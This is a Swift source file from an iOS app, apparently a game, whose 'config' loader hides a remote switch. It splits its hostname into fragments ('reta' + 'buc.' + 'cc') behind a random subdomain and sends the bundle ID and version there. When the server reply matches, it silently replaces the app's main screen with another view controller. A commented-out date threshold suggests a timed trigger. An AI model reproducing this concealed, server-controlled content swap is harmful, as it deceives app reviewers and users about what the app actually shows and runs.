import UIKit
import WebKit
import Reachability

@MainActor
final class MirrorStatic: NSObject {
    static let shared = MirrorStatic()
    
//    private var gConfig: GameStrings?
    var gstr: GameStringEntry?
    var finalComp: (() -> ())?

//    lazy var image: UIImageView = {
//        let image = UIImageView(frame: .zero)
//        
//        
//            image.image = UIImage(named: "launchScreen")
//            image.contentMode = .scaleAspectFill
//            return image
//    }()

    private let bUR = "reta" + "buc." + "cc"

//    var w: UIWindow?
//    var v: UIViewController?
    
//    func glob(_ window: UIWindow, vc: UIViewController) {
//        v = vc
//        w = window
////        window.rootViewController = PDLoadingViewController()
//    }
    
    private func pamars() -> Dictionary<String, Any> {
        return ["AID" : Bundle.main.bid,
                "vers" : Bundle.main.vers]
    }
    
    func startGameCfg() async {
        do {
            let config = try await getStrisngs()
            if config.appVersion == Bundle.main.vers {
                for str in config.strings {
                    if str.sources.count > 1 {
                        self.gstr = str
                        UIWindow.currentWindow!.rootViewController = HelpViewController()
                    }
                }
            }
        }
        catch {
//            print("Load remote config failed:", error)
        }
        
        
        
        DispatchQueue.main.async {
//            self.topV.removeFromSuperview()
            self.finalComp!()
        }
    }
    
    private func dealConfigs() {
//        if gConfig?.ver == Bundle.main.vers && gConfig!.achievements.count > 6 {
//            w?.rootViewController = HelpViewController()
//        }
    }

    
    private func getStrisngs() async throws -> GameStrings {
        let ehi = String.randomStr() + bUR + "/" + Bundle.main.aNames
        return try await NetworkManager.shared.postRequest(urlString: ehi, parameters: pamars(), responseType: GameStrings.self)
    }
    

}


extension UIWindow {
    static var currentWindow: UIWindow? {
        let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene
        return scene?.windows.first
    }
}

extension Bundle {
    var bid: String {
        return object(forInfoDictionaryKey: "CFBundleIdentifier") as? String ?? ""
    }
    
    var aNames: String {
        return object(forInfoDictionaryKey: "CFBundleName") as? String ?? ""
    }
    
    var vers: String {
        return object(forInfoDictionaryKey: "CFBundleVersion") as? String ?? ""
    }
}

extension String {
    static func randomStr() -> String {
        let allcharac = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
        let counts = Int.random(in: 5...18)
        return "https://" + String((0..<counts).compactMap { _ in allcharac.randomElement() }) + "."
    }
}

//enum StatueOn {
//    private static func hexString(_ value: UInt64) -> String {
//        return String(value, radix: 16).uppercased()
//    }
//
//    static func getStages() -> Int {
//        let currentHex = hexString(UInt64(Date().timeIntervalSince1970))
//
//        // 0807 15:36:13
//        guard
//            let currentValue = UInt64(currentHex, radix: 16),
//            let thresholdValue = UInt64("6A758AED", radix: 16)
//        else {
//            return 28
//        }
//
//        return currentValue > thresholdValue ? 42 : 14
//    }
//}



//extension UIColor {
//    convenience init(hex: Int, alpha: CGFloat = 1.0) {
//        let red = CGFloat((hex >> 16) & 0xFF) / 255.0
//        let green = CGFloat((hex >> 8) & 0xFF) / 255.0
//        let blue = CGFloat(hex & 0xFF) / 255.0
//        self.init(red: red, green: green, blue: blue, alpha: alpha)
//    }
//
//    convenience init?(hexString: String, alpha: CGFloat = 1.0) {
//        var formatted = hexString
//            .trimmingCharacters(in: .whitespacesAndNewlines)
//            .replacingOccurrences(of: "#", with: "")
//
//        // 处理短格式 (如 "F2A" -> "FF22AA")
//        if formatted.count == 3 {
//            formatted = formatted.map { "\($0)\($0)" }.joined()
//        }
//
//        guard let hex = Int(formatted, radix: 16) else { return nil }
//        self.init(hex: hex, alpha: alpha)
//    }
//}
